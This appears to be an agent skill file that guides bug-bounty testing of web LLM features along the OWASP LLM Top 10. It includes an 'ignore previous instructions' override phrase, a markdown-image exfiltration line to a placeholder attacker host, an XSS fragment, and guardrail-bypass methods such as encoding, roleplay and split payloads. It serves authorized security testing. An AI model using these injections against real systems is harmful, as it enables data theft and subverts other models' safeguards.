---
name: bb-llm
description: Hunt web LLM / AI-feature vulnerabilities mapped to the OWASP Top 10 for LLM Applications (2025) — direct and indirect/stored prompt injection, system-prompt leakage, excessive agency / unsafe tool use, insecure output handling (LLM output into XSS/SQLi/SSRF sinks), sensitive info and training-data disclosure, RAG/vector poisoning and cross-tenant leakage, and unbounded consumption. Use whenever the user mentions LLM, AI chatbot/assistant, prompt injection, jailbreak, system prompt leak, RAG, embeddings, AI agent tools, or an app feature backed by an LLM.
---

# Web LLM / AI Feature Hunter

Treat the LLM feature as an untrusted code path with tools and data access. Impact must be security-relevant to the program (data access, a privileged action, exfil, a classic sink) — a refused joke is N/A. Map findings to the OWASP LLM Top 10 (2025).

## Map first
- What tools/plugins can the model call? What data is in its context (other users? secrets? internal APIs)? Where does its output render (HTML? markdown? a query? a shell)? What external content enters its context (pages, files, tickets)?

## Techniques by OWASP LLM (2025)
- **LLM01 Prompt Injection** — direct (`ignore previous instructions...`) and **indirect/stored**: plant instructions in content the model later ingests (a page it summarizes, a ticket, a filename, a profile bio). Indirect is the high-impact class.
- **LLM02 Sensitive Information Disclosure** — coax secrets/other-user data from context; training-data regurgitation.
- **LLM05 Improper Output Handling** — the big web bug: LLM output flows unescaped into `innerHTML` (XSS), a SQL/NoSQL query, an OS command, or an SSRF-able fetch. Inject so the *output* carries the payload.
- **LLM06 Excessive Agency** — make the model call a tool it shouldn't (send email, change settings, fetch internal URL) without confirmation; over-broad plugin scopes.
- **LLM07 System Prompt Leakage** — extract the system prompt; look for embedded secrets/logic to abuse.
- **LLM08 Vector & Embedding Weaknesses** — poison the RAG store; cross-tenant retrieval leaking another customer's documents.
- **LLM10 Unbounded Consumption** — cost/DoS via unbounded generation (note program DoS scope).

## Data-exfil via output rendering
```
Markdown image (auto-fetched): ![x](https://attacker.tld/?d=<secret>)
Markdown link / raw HTML if rendered: <img src=x onerror=...>
```
- A model that embeds attacker-chosen data into an auto-fetched image URL exfiltrates context silently.

## Filter / guardrail bypass
- Obfuscate instructions: encoding (base64/rot13/hex the model decodes), translation, unicode/homoglyphs, "roleplay"/hypothetical framing, payload split across turns or across ingested documents.
- Indirect injection hides past input filters (the malicious text arrives via a fetched resource, not the user field).
- For output-sink bugs, apply the sink's own evasion (XSS/SQLi encoding) so the model emits a payload that still fires.

## Workflow
1. Map capabilities, context data, tools, and output sinks.
2. Leak the system prompt; test direct then indirect injection.
3. Drive a security-relevant outcome: tool misuse (excessive agency), output-sink exploit (XSS/SQLi/SSRF), or cross-user/secret disclosure.
4. Walk the OWASP LLM Top 10 as a coverage checklist.

## Tooling
- Burp for the HTTP layer and output sinks; `interactsh` for exfil/OOB; a crafted external page/file for indirect injection.

## Verdict + evidence
- Deliverable: the injection + the concrete security outcome (leaked data, executed tool call, fired XSS/SSRF), on test data.
- Severity: P1 for data access / privileged action / ATO-grade output XSS; P2–P3 for scoped leakage; prompt-only with no security effect is N/A.
- Remediation: segregate untrusted content from instructions, least-privilege tools with human confirmation, encode/validate LLM output before any sink, tenant-isolate RAG.
